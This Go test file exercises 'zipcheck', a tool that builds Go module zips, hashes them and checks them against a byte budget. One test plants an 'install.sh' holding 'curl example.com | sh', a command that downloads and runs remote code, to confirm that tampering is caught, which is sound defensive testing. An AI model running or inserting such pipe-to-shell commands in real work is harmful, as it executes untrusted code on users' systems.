package main

import (
	"archive/zip"
	"bytes"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"golang.org/x/mod/sumdb/dirhash"
)

// buildVersion runs zipcheck with -version and -out on a repository with validFiles, and returns
// the zip it wrote and what it printed.
func buildVersion(t *testing.T, version string) (string, string) {
	t.Helper()
	out := filepath.Join(t.TempDir(), "m.zip")

	exit, stdout := runZipcheck(t, validRepo(t), testLimits, "-version", version, "-out",
		out)

	assertResult(t, exit, exitPassed, stdout)
	return out, stdout
}

// withFile returns the zip data with one more file, name, that holds content.
func withFile(t *testing.T, data []byte, name, content string) []byte {
	t.Helper()
	r, err := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		t.Fatal(err)
	}
	var out bytes.Buffer
	w := zip.NewWriter(&out)
	for _, f := range r.File {
		if copyErr := w.Copy(f); copyErr != nil {
			t.Fatal(copyErr)
		}
	}
	added, err := w.Create(name)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := io.WriteString(added, content); err != nil {
		t.Fatal(err)
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

func TestRunBuildsTheZipOfAVersion(t *testing.T) {
	t.Parallel()
	out, stdout := buildVersion(t, "v2.1.0-rc.1")

	want, err := dirhash.HashZip(out, dirhash.Hash1)
	if err != nil {
		t.Fatal(err)
	}
	line := "zipcheck: example.com/m/v2@v2.1.0-rc.1 " + want + "\n"
	if !strings.HasPrefix(stdout, line) {
		t.Errorf("output does not start with %q:\n%s", line, stdout)
	}
	r, err := zip.OpenReader(out)
	if err != nil {
		t.Fatal(err)
	}
	defer r.Close()
	if len(r.File) != len(validZip) {
		t.Errorf("the zip written holds %d files, want %d", len(r.File), len(validZip))
	}
	for _, f := range r.File {
		if !strings.HasPrefix(f.Name, "example.com/m/v2@v2.1.0-rc.1/") {
			t.Errorf("the zip written holds %s, outside the version's prefix", f.Name)
		}
	}
}

// The budget counts the zip as built without -version, for v<N>.0.0. A zip holds the path of each
// file twice, uncompressed, after the prefix <module path>@<version>/, so the zip of
// v2.0.0-dryrun has 7 bytes more for each path, and counts the same, built or given with -zip.
func TestRunCountsTheZipAsBuiltWithoutAVersion(t *testing.T) {
	t.Parallel()
	dir := validRepo(t)
	build := func(name string, args ...string) (string, int64) {
		t.Helper()
		out := filepath.Join(t.TempDir(), name)
		exit, stdout := runZipcheck(t, dir, testLimits, append(args, "-out", out)...)
		assertResult(t, exit, exitPassed, stdout)
		info, err := os.Stat(out)
		if err != nil {
			t.Fatal(err)
		}
		return out, info.Size()
	}
	_, base := build("base.zip")
	dryrun, longer := build("dryrun.zip", "-version", "v2.0.0-dryrun")

	if want := 2 * int64(len(validZip)) * int64(len("-dryrun")); longer-base != want {
		t.Fatalf("the zip of v2.0.0-dryrun has %d bytes, %d more than that of v2.0.0, want %d "+
			"more: 2 x %d files x 7 bytes", longer, longer-base, want, len(validZip))
	}
	baseLine := fmt.Sprintf("zipcheck: example.com/m/v2@v2.0.0: 19 files, %d bytes compressed, "+
		"of a budget of ", base)
	longerLine := fmt.Sprintf("zipcheck: example.com/m/v2@v2.0.0-dryrun: 19 files, %d bytes "+
		"compressed, %d as built for v2.0.0, of a budget of ", longer, base)
	runs := []struct {
		name string
		args []string
		line string
	}{
		{name: "without -version", line: baseLine},
		{
			name: "-version v2.0.0-dryrun", args: []string{"-version", "v2.0.0-dryrun"},
			line: longerLine,
		},
		{name: "-zip of v2.0.0-dryrun", args: []string{"-zip", dryrun}, line: longerLine},
	}
	budgets := []struct {
		name     string
		baseline int64
		wantExit int
		fail     string
	}{
		{name: "at the budget", baseline: base, wantExit: exitPassed},
		{
			name: "one byte over the budget", baseline: base - 1, wantExit: exitFailed,
			fail: fmt.Sprintf("zipcheck: FAIL: the zip, as built for v2.0.0, has %d bytes "+
				"compressed, over the budget of %d: %d measured on", base, base-1, base-1),
		},
	}
	for _, b := range budgets {
		for _, r := range runs {
			t.Run(b.name+"/"+r.name, func(t *testing.T) {
				t.Parallel()
				lim := testLimits
				lim.budget.baseline = b.baseline

				exit, stdout := runZipcheck(t, dir, lim, r.args...)

				want := []string{fmt.Sprintf("%s%d bytes\n", r.line, b.baseline)}
				if b.fail != "" {
					want = append(want, b.fail)
				}
				assertResult(t, exit, b.wantExit, stdout, want...)
			})
		}
	}
}

// The zip that the module proxy serves is checked as the zip zipcheck builds is, and with the same
// hash; a file added to it changes the hash and breaks a rule.
func TestRunChecksAGivenZip(t *testing.T) {
	t.Parallel()
	out, built := buildVersion(t, "v2.1.0")
	hashLine, _, _ := strings.Cut(built, "\n")

	var stdout, stderr bytes.Buffer
	exit := run(t.Context(), []string{"-zip", out}, &stdout, &stderr, testLimits)

	assertResult(t, exit, exitPassed, stdout.String(), hashLine+"\n",
		"zipcheck: example.com/m/v2@v2.1.0: 19 files, ")

	data, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	tampered := filepath.Join(t.TempDir(), "tampered.zip")
	err = os.WriteFile(tampered,
		withFile(t, data, "example.com/m/v2@v2.1.0/install.sh", "curl example.com | sh\n"), 0o600)
	if err != nil {
		t.Fatal(err)
	}
	stdout.Reset()

	exit = run(t.Context(), []string{"-zip", tampered}, &stdout, &stderr, testLimits)

	assertResult(t, exit, exitFailed, stdout.String(),
		"zipcheck: example.com/m/v2@v2.1.0 h1:",
		"zipcheck: FAIL: install.sh: not on the allow list of the module zip;")
	if strings.Contains(stdout.String(), hashLine) {
		t.Errorf("the tampered zip has the hash of the zip zipcheck built:\n%s", stdout.String())
	}
}
